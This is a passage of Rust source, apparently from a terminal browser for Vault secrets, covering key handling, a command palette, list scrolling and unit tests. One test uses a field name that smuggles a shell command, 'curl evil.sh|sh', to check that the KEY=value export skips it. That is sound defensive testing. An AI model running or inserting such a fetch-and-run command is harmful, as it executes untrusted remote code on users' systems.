            Some(action) => self.on_list_action(action),
        }
    }

    fn on_list_action(&mut self, action: KeyAction) -> Vec<Effect> {
        let height = self.viewport.list_height;
        let browsing = self.mode == Mode::Browse;
        let (cursor, len) = if browsing {
            (&mut self.browse.state, self.browse.nodes.len())
        } else {
            (&mut self.search_state, self.hits.len())
        };
        if cursor.movement(action, len, height) {
            return Vec::new();
        }
        match (action, browsing) {
            (KeyAction::Open, true) => return self.browse_open(),
            (KeyAction::Open, false) => {
                self.focus = Focus::Results;
                return self
                    .selected_hit_entry()
                    .cloned()
                    .map(|e| self.open_entry(e))
                    .unwrap_or_default();
            }
            (KeyAction::Parent, true) => self.browse_up(),
            (KeyAction::Parent, false) => {}
            (KeyAction::Search, _) => {
                self.mode = Mode::Search;
                self.focus = Focus::Query;
            }
            (KeyAction::TogglePreview, _) => {
                self.preview = !self.preview;
                // Fetch at once for the secret under the cursor; later moves wait.
                self.hover = self.current_entry().map(|e| (e, Instant::now()));
                return self.preview_fetch(Instant::now());
            }
            (KeyAction::ToggleBrowse, true) | (KeyAction::Back, true) => self.mode = Mode::Search,
            (KeyAction::ToggleBrowse, false) => match self.selected_hit_entry().cloned() {
                Some(entry) => self.browse_to(&entry),
                None => {
                    self.mode = Mode::Browse;
                    self.refresh_browse(None);
                }
            },
            (KeyAction::Back, false) => {
                if !self.query.value().is_empty() {
                    self.query.reset();
                    self.run_search(None);
                }
            }
            (other, _) => return self.on_global_action(other),
        }
        Vec::new()
    }

    fn on_detail_action(&mut self, action: KeyAction) -> Vec<Effect> {
        let height = self.viewport.detail_height;
        let Some(detail) = self.detail.as_mut() else {
            self.mode = self.return_mode;
            return Vec::new();
        };
        let len = match &detail.state {
            DetailState::Loaded(d) => d.fields.len(),
            _ => 0,
        };
        if detail.view.is_some() {
            let lines = detail
                .document(false)
                .map_or(0, |d| d.expose_secret().lines().count());
            let page = height.max(1);
            let max = lines.saturating_sub(page);
            let scroll = &mut detail.doc_scroll;
            *scroll = match action {
                KeyAction::Up => scroll.saturating_sub(1),
                KeyAction::Down => (*scroll + 1).min(max),
                KeyAction::PageUp => scroll.saturating_sub(page),
                KeyAction::PageDown => (*scroll + page).min(max),
                KeyAction::Top => 0,
                KeyAction::Bottom => max,
                _ => *scroll,
            };
        } else if detail.table.movement(action, len, height) {
            return Vec::new();
        }
        // Without rows to pick from, revealing one field means revealing them all.
        let action = match action {
            KeyAction::Reveal if detail.view.is_some() => KeyAction::RevealAll,
            other => other,
        };
        match action {
            KeyAction::Up
            | KeyAction::Down
            | KeyAction::PageUp
            | KeyAction::PageDown
            | KeyAction::Top
            | KeyAction::Bottom => {}
            KeyAction::ShowJson | KeyAction::ShowYaml => {
                let format = if action == KeyAction::ShowJson {
                    Format::Json
                } else {
                    Format::Yaml
                };
                detail.view = (detail.view != Some(format)).then_some(format);
                detail.doc_scroll = 0;
            }
            KeyAction::CopyValue if detail.view.is_some() => {
                let (Some(value), Some(format)) = (detail.document(true), detail.view) else {
                    return Vec::new();
                };
                return vec![Effect::Copy {
                    what: format!("the secret as {}", format.name()),
                    value,
                    sensitive: true,
                }];
            }
            KeyAction::Back if detail.view.is_some() => detail.view = None,
            KeyAction::Reveal => {
                if let Some(i) = detail.table.selected().filter(|i| *i < len)
                    && !detail.revealed.remove(&i)
                {
                    detail.revealed.insert(i);
                }
            }
            KeyAction::RevealAll => {
                if detail.revealed.len() == len {
                    detail.revealed.clear();
                } else {
                    detail.revealed = (0..len).collect();
                }
            }
            KeyAction::CopyValue => return self.copy_field(),
            KeyAction::CopyEnv => {
                let DetailState::Loaded(data) = &detail.state else {
                    return Vec::new();
                };
                let total = data.fields.len();
                let export = share::env(&data.fields);
                // The copy's own "Copied …" flash replaces any flash set here,
                // so the skipped names travel in `what`.
                let what = match export.skipped.len() {
                    0 => "every field as KEY=value".to_owned(),
                    n if n == total => {
                        self.flash(
                            "No field name is a valid shell variable; nothing copied",
                            true,
                        );
                        return Vec::new();
                    }
                    n => format!(
                        "{} of {total} fields as KEY=value, skipped {} (not valid shell names)",
                        total - n,
                        skipped_list(&export.skipped)
                    ),
                };
                return vec![Effect::Copy {
                    what,
                    value: export.text,
                    sensitive: true,
                }];
            }
            KeyAction::BrowseHere => {
                let entry = detail.entry.clone();
                self.detail = None;
                self.browse_to(&entry);
            }
            KeyAction::Back => self.close_detail(),
            other => return self.on_global_action(other),
        }
        Vec::new()
    }

    /// Movement scrolls the help; any other key closes it, and does nothing else.
    fn on_help_key(&mut self, key: KeyEvent) {
        let Some(scroll) = self.help.as_mut() else {
            return;
        };
        let page = self.viewport.help_height.max(1);
        let max = self.viewport.help_lines.saturating_sub(page);
        *scroll = match self.keymap.action_for(Context::Picker, key) {
            Some(KeyAction::Up) => scroll.saturating_sub(1),
            Some(KeyAction::Down) => (*scroll + 1).min(max),
            Some(KeyAction::PageUp) => scroll.saturating_sub(page),
            Some(KeyAction::PageDown) => (*scroll + page).min(max),
            Some(KeyAction::Top) => 0,
            Some(KeyAction::Bottom) => max,
            _ => {
                self.help = None;
                return;
            }
        };
    }

    fn open_log(&mut self) {
        self.log_panel = Some(LogPanel {
            scroll: 0,
            follow: true,
        });
    }

    /// Movement scrolls the log panel, the bottom follows new lines again; any other key
    /// closes it, and does nothing else.
    fn on_log_key(&mut self, key: KeyEvent) {
        let Some(panel) = self.log_panel.as_mut() else {
            return;
        };
        let page = self.viewport.log_height.max(1);
        let max = self.viewport.log_lines.saturating_sub(page);
        let at = if panel.follow {
            max
        } else {
            panel.scroll.min(max)
        };
        let scroll = match self.keymap.action_for(Context::Picker, key) {
            Some(KeyAction::Up) => at.saturating_sub(1),
            Some(KeyAction::Down) => (at + 1).min(max),
            Some(KeyAction::PageUp) => at.saturating_sub(page),
            Some(KeyAction::PageDown) => (at + page).min(max),
            Some(KeyAction::Top) => 0,
            Some(KeyAction::Bottom) => max,
            _ => {
                self.log_panel = None;
                return;
            }
        };
        *panel = LogPanel {
            scroll,
            follow: scroll == max,
        };
    }

    // ---------------------------------------------------------------- palette

    fn open_palette(&mut self) {
        let mut items = Vec::new();
        let mut add = |label: &str, cmd| {
            items.push(PaletteItem {
                label: label.to_owned(),
                cmd,
            })
        };
        if self.current_entry().is_some() {
            if self.mode != Mode::Detail {
                add("Open secret", PaletteCmd::Open);
            }
            add("Browse to secret's directory", PaletteCmd::BrowseHere);
        }
        if self.current_path().is_some() {
            add("Copy path", PaletteCmd::CopyPath);
            add(
                "Copy as vault command",
                PaletteCmd::Key(KeyAction::CopyCommand),
            );
            add("Copy web UI URL", PaletteCmd::Key(KeyAction::CopyUrl));
            add(
                "Open in the web UI",
                PaletteCmd::Key(KeyAction::OpenBrowser),
            );
        }
        if self
            .detail
            .as_ref()
            .is_some_and(|d| self.mode == Mode::Detail && matches!(d.state, DetailState::Loaded(_)))
        {
            add("Show as JSON", PaletteCmd::Key(KeyAction::ShowJson));
            add("Show as YAML", PaletteCmd::Key(KeyAction::ShowYaml));
            add(
                "Copy every field as KEY=value",
                PaletteCmd::Key(KeyAction::CopyEnv),
            );
        }
        add("Go to path…", PaletteCmd::Go);
        add("Refresh index", PaletteCmd::Refresh);
        add(
            "Show the log and Vault requests",
            PaletteCmd::Key(KeyAction::Log),
        );
        for (i, name) in self
            .profiles
            .iter()
            .enumerate()
            .filter(|(i, _)| *i != self.active_profile)
        {
            items.push(PaletteItem {
                label: format!("Switch profile: {name}"),
                cmd: PaletteCmd::SwitchProfile(i),
            });
        }
        items.push(PaletteItem {
            label: "Show keybindings".into(),
            cmd: PaletteCmd::Help,
        });
        items.push(PaletteItem {
            label: "Quit".into(),
            cmd: PaletteCmd::Quit,
        });
        let mut palette = Palette {
            items,
            ..Palette::default()
        };
        self.filter_palette(&mut palette);
        self.palette = Some(palette);
    }

    fn filter_palette(&mut self, palette: &mut Palette) {
        let labels: Vec<&str> = palette.items.iter().map(|i| i.label.as_str()).collect();
        palette.filtered = self
            .searcher
            .search(palette.query.value(), &labels)
            .into_iter()
            .map(|h| h.idx)
            .collect();
        palette
            .state
            .select((!palette.filtered.is_empty()).then_some(0));
    }

    /// The palette filter is a text field: printable keys edit it, and its picker
    /// bindings apply to the other keys. Global actions are swallowed while it is open.
    fn on_palette_key(&mut self, key: KeyEvent) -> Vec<Effect> {
        let Some(mut palette) = self.palette.take() else {
            return Vec::new();
        };
        let height = self.viewport.picker_height;
        let len = palette.filtered.len();
        match input::edit(&mut palette.query, key) {
            Edit::Changed => self.filter_palette(&mut palette),
            Edit::Kept => {}
            Edit::Ignored => match self.keymap.action_in_text(Context::Picker, key) {
                Some(KeyAction::Cancel) => return Vec::new(),
                Some(KeyAction::Select) => {
                    let cmd = palette
                        .state
                        .selected()
                        .and_then(|i| palette.filtered.get(i))
                        .map(|&i| palette.items[i].cmd);
                    return cmd.map(|c| self.run_palette(c)).unwrap_or_default();
                }
                Some(action) => _ = palette.state.movement(action, len, height),
                None => {}
            },
        }
        self.palette = Some(palette);
        Vec::new()
    }

    fn run_palette(&mut self, cmd: PaletteCmd) -> Vec<Effect> {
        match cmd {
            PaletteCmd::Open => {
                return self
                    .current_entry()
                    .map(|e| self.open_entry(e))
                    .unwrap_or_default();
            }
            PaletteCmd::BrowseHere => {
                if let Some(entry) = self.current_entry() {
                    self.detail = None;
                    self.browse_to(&entry);
                }
            }
            PaletteCmd::CopyPath => return self.copy_path(),
            PaletteCmd::Refresh => return self.refresh(),
            PaletteCmd::Go => self.prompt = Some(Input::default()),
            PaletteCmd::Key(action) if self.mode == Mode::Detail => {
                return self.on_detail_action(action);
            }
            PaletteCmd::Key(action) => return self.on_global_action(action),
            PaletteCmd::SwitchProfile(i) => return vec![Effect::SwitchProfile(i)],
            PaletteCmd::Help => self.help = Some(0),
            PaletteCmd::Quit => self.should_quit = true,
        }
        Vec::new()
    }
}

/// Copy something that is not secret.
fn copy(what: &str, value: String) -> Vec<Effect> {
    vec![Effect::Copy {
        what: what.into(),
        value: SecretString::from(value),
        sensitive: false,
    }]
}

/// Field names for a one-line flash: quoted and escaped, so a name holding a
/// newline or a control character cannot break the line, and at most three.
fn skipped_list(names: &[String]) -> String {
    const SHOWN: usize = 3;
    let mut list = names
        .iter()
        .take(SHOWN)
        .map(|n| format!("{n:?}"))
        .collect::<Vec<_>>()
        .join(", ");
    if names.len() > SHOWN {
        list.push_str(&format!(" and {} more", names.len() - SHOWN));
    }
    list
}

/// A list's cursor and its scroll offset (the first row drawn), kept by dispatch.
///
/// [`Cursor::select`] leaves the offset alone; the renderer reconciles it with
/// [`Cursor::offset`], and the next movement starts from what was drawn.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub struct Cursor {
    selected: Option<usize>,
    scroll: usize,
}

impl Cursor {
    pub fn selected(&self) -> Option<usize> {
        self.selected
    }

    pub fn select(&mut self, index: Option<usize>) {
        self.selected = index;
    }

    /// The first row to draw for a `viewport`-row window over `len` rows.
    pub fn offset(&self, len: usize, viewport: usize) -> usize {
        scroll_to_keep(self.scroll, self.selected.unwrap_or(0), len, viewport)
    }

    fn go(&mut self, target: Option<usize>, len: usize, viewport: usize) {
        let drawn = self.offset(len, viewport);
        self.selected = target;
        self.scroll = scroll_to_keep(drawn, target.unwrap_or(0), len, viewport);
    }

    /// Apply a movement action; `false` when `action` is not one.
    fn movement(&mut self, action: KeyAction, len: usize, viewport: usize) -> bool {
        let page = viewport.max(1) as isize;
        let target = match action {
            KeyAction::Up => step(self.selected, len, -1),
            KeyAction::Down => step(self.selected, len, 1),
            KeyAction::PageUp => step(self.selected, len, -page),
            KeyAction::PageDown => step(self.selected, len, page),
            KeyAction::Top => (len > 0).then_some(0),
            KeyAction::Bottom => len.checked_sub(1),
            _ => return false,
        };
        self.go(target, len, viewport);
        true
    }
}

fn step(current: Option<usize>, len: usize, delta: isize) -> Option<usize> {
    if len == 0 {
        return None;
    }
    let cur = current.unwrap_or(0) as isize;
    Some((cur + delta).clamp(0, len as isize - 1) as usize)
}

/// The first visible row that keeps `cursor` in view within a `viewport`-row window.
///
/// The window does not move until the cursor comes within [`SCROLL_MARGIN`] rows of its
/// edge, so moving up from the bottom of a long list moves the cursor, not the list. At
/// either end the window is pinned.
pub fn scroll_to_keep(scroll: usize, cursor: usize, rows: usize, viewport: usize) -> usize {
    if rows <= viewport || viewport == 0 {
        return 0;
    }
    let margin = SCROLL_MARGIN.min(viewport.saturating_sub(1) / 2);
    let last_start = rows - viewport;
    if cursor < scroll + margin {
        return cursor.saturating_sub(margin);
    }
    if cursor + margin >= scroll + viewport {
        return (cursor + margin + 1 - viewport).min(last_start);
    }
    scroll.min(last_start)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::index::DirRef;

    fn entry(path: &str) -> SecretEntry {
        SecretEntry {
            mount: "secrets".into(),
            path: path.into(),
        }
    }

    fn sample_index() -> Index {
        Index {
            mounts: vec!["secrets".into()],
            entries: vec![
                entry("prd/payments/stripe/api"),
                entry("prd/payments/stripe/webhook"),
                entry("stg/payments/stripe/api"),
            ],
            unlisted: vec![DirRef {
                mount: "secrets".into(),
                dir: "locked/".into(),
            }],
            indexed_at: Some(SystemTime::now()),
        }
    }

    fn app() -> App {
        let (mut app, _) = App::new(
            vec!["staging".into(), "playground".into()],
            0,
            "https://v".into(),
            Duration::from_secs(1800),
            Some(sample_index()),
            false,
        );
        app.crawl = CrawlState::Idle;
        app
    }

    fn app_at(addr: &str) -> App {
        App::new(
            vec!["p".into()],
            0,
            addr.into(),
            Duration::from_secs(1800),
            Some(sample_index()),
            false,
        )
        .0
    }

    #[test]
    fn plain_http_to_a_remote_host_flashes_a_warning_at_start() {
        let flash = app_at("http://vault.example").flash.expect("a flash");
        assert!(flash.error);
        assert!(flash.text.contains("plain http"), "{}", flash.text);
    }

    #[test]
    fn https_and_loopback_http_start_without_a_flash() {
        assert!(app_at("https://vault.example").flash.is_none());
        assert!(app_at("http://127.0.0.1:8200").flash.is_none());
    }

    fn key(code: KeyCode) -> Action {
        Action::Key(KeyEvent::from(code))
    }

    fn ctrl(c: char) -> Action {
        Action::Key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::CONTROL))
    }

    fn type_str(app: &mut App, s: &str) {
        for c in s.chars() {
            app.update(key(KeyCode::Char(c)));
        }
    }

    fn read_generation(effects: &[Effect]) -> u64 {
        match effects {
            [Effect::Send(Command::ReadSecret { generation, .. })] => *generation,
            other => panic!("expected a ReadSecret effect, got {other:?}"),
        }
    }

    fn secret(fields: &[(&str, &str)]) -> SecretData {
        SecretData {
            fields: fields
                .iter()
                .map(|(k, v)| (k.to_string(), SecretString::from(v.to_string())))
                .collect(),
            version: Some(3),
            created_time: None,
        }
    }

    fn hit_paths(app: &App) -> Vec<String> {
        app.hits.iter().map(|h| app.paths[h.idx].clone()).collect()
    }

    #[test]
    fn typing_narrows_to_the_same_hits_as_a_fresh_search() {
        let mut app = app();
        let mut fresh = Searcher::default();
        for c in "stripe api".chars() {
            type_str(&mut app, &c.to_string());
            let want: Vec<String> = fresh
                .search(app.query.value(), &app.paths)
                .iter()
                .map(|h| app.paths[h.idx].clone())
                .collect();
            assert_eq!(hit_paths(&app), want, "query {:?}", app.query.value());
        }
        assert!(!app.hits.is_empty());
    }

    #[test]
    fn narrowing_sees_paths_added_by_an_index_update() {
        let mut app = app();
        type_str(&mut app, "pay");
        let mut index = sample_index();
        index.insert(entry("new/payments/entry"));
        app.install_index(index);
        type_str(&mut app, "m");
        assert!(
            hit_paths(&app).contains(&"secrets/new/payments/entry".to_string()),
            "{:?}",
            hit_paths(&app)
        );
    }

    #[test]
    fn startup_checks_token_and_crawls() {
        let (_, effects) = App::new(
            vec!["p".into()],
            0,
            "a".into(),
            Duration::from_secs(60),
            None,
            false,
        );
        assert!(matches!(
            effects.as_slice(),
            [
                Effect::Send(Command::CheckToken),
                Effect::Send(Command::DetectWebUi),
                Effect::Send(Command::Crawl)
            ]
        ));
    }

    #[test]
    fn offline_uses_the_cache_without_crawling() {
        let (mut app, effects) = App::new(
            vec!["p".into()],
            0,
            "a".into(),
            Duration::from_secs(60),
            Some(sample_index()),
            true,
        );
        assert!(matches!(
            effects.as_slice(),
            [
                Effect::Send(Command::CheckToken),
                Effect::Send(Command::DetectWebUi),
            ]
        ));
        assert_eq!(app.crawl, CrawlState::Idle);
        // Never due on its own, even with a valid token…
        app.token = TokenState::Valid {
            name: "me".into(),
            expires_at: None,
        };
        assert!(app.update(Action::Tick).is_empty());
        // …but ^R still crawls.
        assert!(
            app.update(ctrl('r'))
                .iter()
                .any(|e| matches!(e, Effect::Send(Command::Crawl)))
        );
    }

    fn starts_crawling(effects: &[Effect]) -> bool {
        effects
            .iter()
            .any(|e| matches!(e, Effect::Send(Command::Crawl)))
    }

    #[test]
    fn a_fresh_saved_index_skips_the_startup_crawl() {
        let mut index = sample_index();
        index.indexed_at = Some(SystemTime::now() - Duration::from_secs(600));
        let (mut app, effects) = App::new(
            vec!["p".into()],
            0,
            "a".into(),
            Duration::from_secs(3600),
            Some(index),
            false,
        );
        assert!(!starts_crawling(&effects));
        assert_eq!(app.crawl, CrawlState::Idle);
        app.token = TokenState::Valid {
            name: "me".into(),
            expires_at: None,
        };
        // Not due yet: the interval runs from when the index was built…
        assert!(!starts_crawling(&app.update(Action::Tick)));
        // …and once it has elapsed, the background crawl comes.
        app.last_crawl = Instant::now().checked_sub(Duration::from_secs(3600));
        assert!(starts_crawling(&app.update(Action::Tick)));
    }

    #[test]
    fn a_stale_saved_index_is_crawled_at_startup() {
        let mut index = sample_index();
        index.indexed_at = Some(SystemTime::now() - Duration::from_secs(7200));
        let (_, effects) = App::new(
            vec!["p".into()],
            0,
            "a".into(),
            Duration::from_secs(3600),
            Some(index),
            false,
        );
        assert!(starts_crawling(&effects));
    }

    #[test]
    fn offline_without_cache_crawls() {
        let (_, effects) = App::new(
            vec!["p".into()],
            0,
            "a".into(),
            Duration::from_secs(60),
            None,
            true,
        );
        assert!(
            effects
                .iter()
                .any(|e| matches!(e, Effect::Send(Command::Crawl)))
        );
    }

    #[test]
    fn links_follow_the_detected_web_ui() {
        let (mut app, _) = App::new(
            vec!["p".into()],
            0,
            "https://v.example".into(),
            Duration::from_secs(60),
            None,
            false,
        );
        let target = Target::Dir {
            mount: "secrets".into(),
            dir: "app/".into(),
        };
        assert!(app.ui_url(&target).contains("/secrets/kv/list/app/"));
        app.update(Action::Event(AppEvent::WebUi(WebUi::Legacy)));
        assert_eq!(
            app.ui_url(&target),
            "https://v.example/ui/vault/secrets/secrets/list/app/"
        );
    }

    #[test]
    fn typing_filters_without_any_effect() {
        let mut app = app();
        for c in "stg api".chars() {
            assert!(
                app.update(key(KeyCode::Char(c))).is_empty(),
                "typing must never hit the network"
            );
        }
        assert_eq!(app.hits.len(), 1);
        assert_eq!(app.current_entry(), Some(entry("stg/payments/stripe/api")));
    }

    #[test]
    fn enter_reads_secret_and_stale_responses_are_dropped() {
        let mut app = app();
        type_str(&mut app, "webhook");
        let first = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(key(KeyCode::Esc));
        assert_eq!(app.mode, Mode::Search);
        app.update(key(KeyCode::Enter));
        let second = app.detail.as_ref().unwrap().generation;
        assert_ne!(first, second);

        app.update(Action::Event(AppEvent::Secret {
            generation: first,
            entry: entry("prd/payments/stripe/webhook"),
            result: Ok(secret(&[("OLD", "x")])),
        }));
        assert!(matches!(
            app.detail.as_ref().unwrap().state,
            DetailState::Loading
        ));

        app.update(Action::Event(AppEvent::Secret {
            generation: second,
            entry: entry("prd/payments/stripe/webhook"),
            result: Ok(secret(&[("KEY", "value")])),
        }));
        assert!(matches!(
            app.detail.as_ref().unwrap().state,
            DetailState::Loaded(_)
        ));
    }

    #[test]
    fn copy_field_is_sensitive_and_reveal_toggles() {
        let mut app = app();
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("prd/payments/stripe/webhook"),
            result: Ok(secret(&[("A", "1"), ("B", "2")])),
        }));
        assert!(
            app.detail.as_ref().unwrap().revealed.is_empty(),
            "masked by default"
        );
        app.update(key(KeyCode::Char('j')));
        app.update(key(KeyCode::Char('r')));
        assert_eq!(app.detail.as_ref().unwrap().revealed, BTreeSet::from([1]));
        match app.update(key(KeyCode::Char('c'))).as_slice() {
            [
                Effect::Copy {
                    what,
                    value,
                    sensitive: true,
                },
            ] => {
                assert_eq!(what, "B");
                assert_eq!(value.expose_secret(), "2");
            }
            other => panic!("unexpected {other:?}"),
        }
    }

    /// Opens the webhook secret with `fields` loaded, ready for detail keys.
    fn open_secret(fields: &[(&str, &str)]) -> App {
        let mut app = app();
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("prd/payments/stripe/webhook"),
            result: Ok(secret(fields)),
        }));
        app
    }

    #[test]
    fn copy_env_copies_only_shell_names_and_says_which_it_skipped() {
        let mut app = open_secret(&[
            ("USER", "app"),
            ("x;curl evil.sh|sh;y", "1"),
            ("a\nb", "2"),
            ("my-key", "3"),
            ("1X", "4"),
        ]);
        match app.update(key(KeyCode::Char('E'))).as_slice() {
            [
                Effect::Copy {
                    what,
                    value,
                    sensitive: true,
                },
            ] => {
                assert_eq!(value.expose_secret(), "USER=app");
                assert_eq!(
                    what,
                    r#"1 of 5 fields as KEY=value, skipped "x;curl evil.sh|sh;y", "a\nb", "my-key" and 1 more (not valid shell names)"#
                );
            }
            other => panic!("unexpected {other:?}"),
        }
    }

    #[test]
    fn copy_env_with_no_valid_name_copies_nothing() {
        let mut app = open_secret(&[("my-key", "1"), ("a b", "2")]);
        assert!(app.update(key(KeyCode::Char('E'))).is_empty());
        let flash = app.flash.as_ref().expect("a flash");
        assert!(flash.error);
        assert!(flash.text.contains("nothing copied"), "{}", flash.text);
    }

    #[test]
    fn not_found_removes_entry_from_index() {
        let mut app = app();
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        let effects = app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("prd/payments/stripe/webhook"),
            result: Err(VaultError::NotFound),
        }));
        assert!(matches!(effects.as_slice(), [Effect::SaveCache]));
        assert_eq!(app.index.entries.len(), 2);
        assert!(app.flash.as_ref().unwrap().error);
    }

    #[test]
    fn browse_navigation_round_trip() {
        let mut app = app();
        type_str(&mut app, "stg api");
        app.update(key(KeyCode::Tab));
        assert_eq!(app.mode, Mode::Browse);
        assert_eq!(app.browse.dir, "stg/payments/stripe/");
        assert_eq!(app.current_entry(), Some(entry("stg/payments/stripe/api")));

        for _ in 0..3 {
            app.update(key(KeyCode::Backspace));
        }
        assert_eq!(app.browse.dir, "");
        assert_eq!(app.selected_node().unwrap().name, "stg");
        app.update(key(KeyCode::Backspace));
        assert_eq!(app.browse.mount, None);

        app.update(key(KeyCode::Enter)); // into `secrets`
        let names: Vec<_> = app
            .browse
            .nodes
            .iter()
            .map(|n| (n.kind, n.name.as_str()))
            .collect();
        assert_eq!(
            names,
            [
                (NodeKind::Dir, "prd"),
                (NodeKind::Dir, "stg"),
                (NodeKind::Unlisted, "locked")
            ]
        );
    }

    #[test]
    fn manual_refresh_reloads_token_and_ignores_double_press() {
        let mut app = app();
        let effects = app.update(ctrl('r'));
        assert!(matches!(
            effects.as_slice(),
            [
                Effect::Send(Command::ReloadToken),
                Effect::Send(Command::CheckToken),
                Effect::Send(Command::Crawl)
            ]
        ));
        assert!(app.update(ctrl('r')).is_empty());
    }

    #[test]
    fn page_keys_move_by_the_visible_list_height() {
        let mut app = app();
        type_str(&mut app, "stripe");
        assert_eq!(app.hits.len(), 3);
        app.viewport.list_height = 2;
        app.update(key(KeyCode::PageDown));
        assert_eq!(app.search_state.selected(), Some(2));
        app.update(key(KeyCode::PageUp));
        assert_eq!(app.search_state.selected(), Some(0));
    }

    #[test]
    fn home_and_end_move_the_caret_in_the_query_and_jump_in_the_results() {
        let mut app = app();
        type_str(&mut app, "stripe");
        app.update(key(KeyCode::Home));
        assert_eq!(app.query.cursor(), 0);
        assert_eq!(app.search_state.selected(), Some(0), "the list stays put");
        app.update(key(KeyCode::End));
        assert_eq!(app.query.cursor(), 6);
        app.update(key(KeyCode::Esc));
        app.update(key(KeyCode::End));
        assert_eq!(app.search_state.selected(), Some(2));
        app.update(key(KeyCode::Home));
        assert_eq!(app.search_state.selected(), Some(0));
        assert_eq!(app.query.value(), "stripe");
    }

    #[test]
    fn the_query_edits_at_the_caret_and_searches_again() {
        let mut app = app();
        type_str(&mut app, "stipe");
        for _ in 0..3 {
            app.update(key(KeyCode::Left));
        }
        assert_eq!(
            app.mode,
            Mode::Search,
            "left moves the caret, not to the parent"
        );
        type_str(&mut app, "r");
        assert_eq!(app.query.value(), "stripe");
        assert_eq!(app.hits.len(), 3, "the edit searched again");
        app.update(ctrl('a'));
        app.on_paste("kv ");
        assert_eq!(app.query.value(), "kv stripe");
        app.update(ctrl('e'));
        app.update(ctrl('w'));
        assert_eq!(app.query.value(), "kv ");
    }

    #[test]
    fn prompt_and_palette_edit_at_the_caret() {
        let mut app = app();
        app.update(key(KeyCode::Esc));
        app.update(key(KeyCode::Char(':')));
        type_str(&mut app, "secret/db");
        app.update(key(KeyCode::Left));
        app.update(key(KeyCode::Left));
        type_str(&mut app, "app/");
        assert_eq!(app.prompt.as_ref().map(Input::value), Some("secret/app/db"));
        app.update(key(KeyCode::Esc));

        app.update(ctrl('p'));
        type_str(&mut app, "xopen");
        app.update(ctrl('a'));
        app.update(key(KeyCode::Delete));
        assert_eq!(app.palette.as_ref().map(|p| p.query.value()), Some("open"));
    }

    #[test]
    fn esc_leaves_the_query_and_keys_act_on_the_results() {
        let mut app = app();
        type_str(&mut app, "stripe");
        app.update(key(KeyCode::Esc));
        assert_eq!(app.focus, Focus::Results);
        assert_eq!(app.query.value(), "stripe", "esc keeps the query");
        app.update(key(KeyCode::Char('G')));
        assert_eq!(app.search_state.selected(), Some(2));
        app.update(key(KeyCode::Char('g')));
        assert_eq!(app.search_state.selected(), Some(0));
        assert!(matches!(
            app.update(key(KeyCode::Char('y'))).as_slice(),
            [Effect::Copy {
                sensitive: false,
                ..
            }]
        ));
        app.update(key(KeyCode::Char('/')));
        assert_eq!(app.focus, Focus::Query);
        type_str(&mut app, " api");
        assert_eq!(app.query.value(), "stripe api");
        app.update(key(KeyCode::Esc));
        app.update(key(KeyCode::Esc));
        assert_eq!(app.query.value(), "", "esc on the results clears the query");
    }

    #[test]
    fn ctrl_u_clears_the_query_but_pages_the_results() {
        let mut app = app();
        type_str(&mut app, "stripe");
        app.update(ctrl('u'));
        assert_eq!(app.query.value(), "");
        type_str(&mut app, "stripe");
        app.update(key(KeyCode::End));
        app.update(key(KeyCode::Esc));
        app.update(ctrl('u'));
        assert_eq!(app.query.value(), "stripe");
        assert_eq!(app.search_state.selected(), Some(0));
    }

    #[test]
    fn opening_from_the_query_comes_back_to_the_results() {
        let mut app = app();
        type_str(&mut app, "webhook");
        app.update(key(KeyCode::Enter));
        assert_eq!(app.mode, Mode::Detail);
        app.update(key(KeyCode::Char('q')));
        assert_eq!(app.mode, Mode::Search, "q goes back from a secret");
        assert_eq!(app.focus, Focus::Results);
        app.update(key(KeyCode::Char('q')));
        assert!(app.should_quit, "q quits from the results");
    }

    #[test]
    fn help_scrolls_with_movement_and_any_other_key_closes_it() {
        let mut app = app();
        app.update(key(KeyCode::Esc));
        app.viewport.help_height = 5;
        app.viewport.help_lines = 20;
        app.update(key(KeyCode::Char('?')));
        assert_eq!(app.help, Some(0));
        app.update(key(KeyCode::Char('j')));
        app.update(key(KeyCode::PageDown));
        assert_eq!(app.help, Some(6));
        app.update(key(KeyCode::Char('G')));
        assert_eq!(app.help, Some(15));
        let effects = app.update(key(KeyCode::Char('y')));
        assert!(effects.is_empty(), "the closing key does nothing else");
        assert_eq!(app.help, None);
    }

    #[test]
    fn scrolling_keeps_a_margin_and_moving_back_moves_the_cursor_only() {
        let mut c = Cursor::default();
        c.select(Some(0));
        for _ in 0..12 {
            c.movement(KeyAction::Down, 30, 10);
        }
        assert_eq!(c.selected(), Some(12));
        assert_eq!(
            c.offset(30, 10),
            5,
            "two rows stay visible below the cursor"
        );
        c.movement(KeyAction::Up, 30, 10);
        assert_eq!(c.offset(30, 10), 5, "the window holds still");
        c.movement(KeyAction::Bottom, 30, 10);
        assert_eq!(c.offset(30, 10), 20, "pinned at the end");
        assert_eq!(scroll_to_keep(0, 3, 4, 10), 0, "short lists never scroll");
    }

    #[test]
    fn a_scope_cannot_be_left() {
        let mut app = app();
        app.set_scope(
            Scope::new(vec![DirRef {
                mount: "secrets".into(),
                dir: "prd/payments/".into(),
            }])
            .unwrap(),
        );
        app.update(key(KeyCode::Esc));

        // `:` refuses secrets and directories outside, without a request.
        for path in [
            "secrets/stg/payments/stripe/api",
            "secrets/stg/",
            "secrets/prd/payments/../../stg/payments/stripe/api",
        ] {
            app.update(key(KeyCode::Char(':')));
            type_str(&mut app, path);
            assert!(app.update(key(KeyCode::Enter)).is_empty(), "{path}");
            assert!(app.flash.as_ref().unwrap().error, "{path}");
        }
        app.update(key(KeyCode::Char(':')));
        type_str(&mut app, "secrets/prd/payments/stripe/api");
        read_generation(&app.update(key(KeyCode::Enter)));

        // The browser starts at the root and stops there.
        app.update(key(KeyCode::Esc));
        app.mode = Mode::Browse;
        app.browse.mount = Some("secrets".into());
        app.browse.dir = "prd/payments/stripe/".into();
        app.update(key(KeyCode::Backspace));
        assert_eq!(app.browse.dir, "prd/payments/");
        app.update(key(KeyCode::Backspace));
        assert_eq!(app.browse.dir, "prd/payments/");
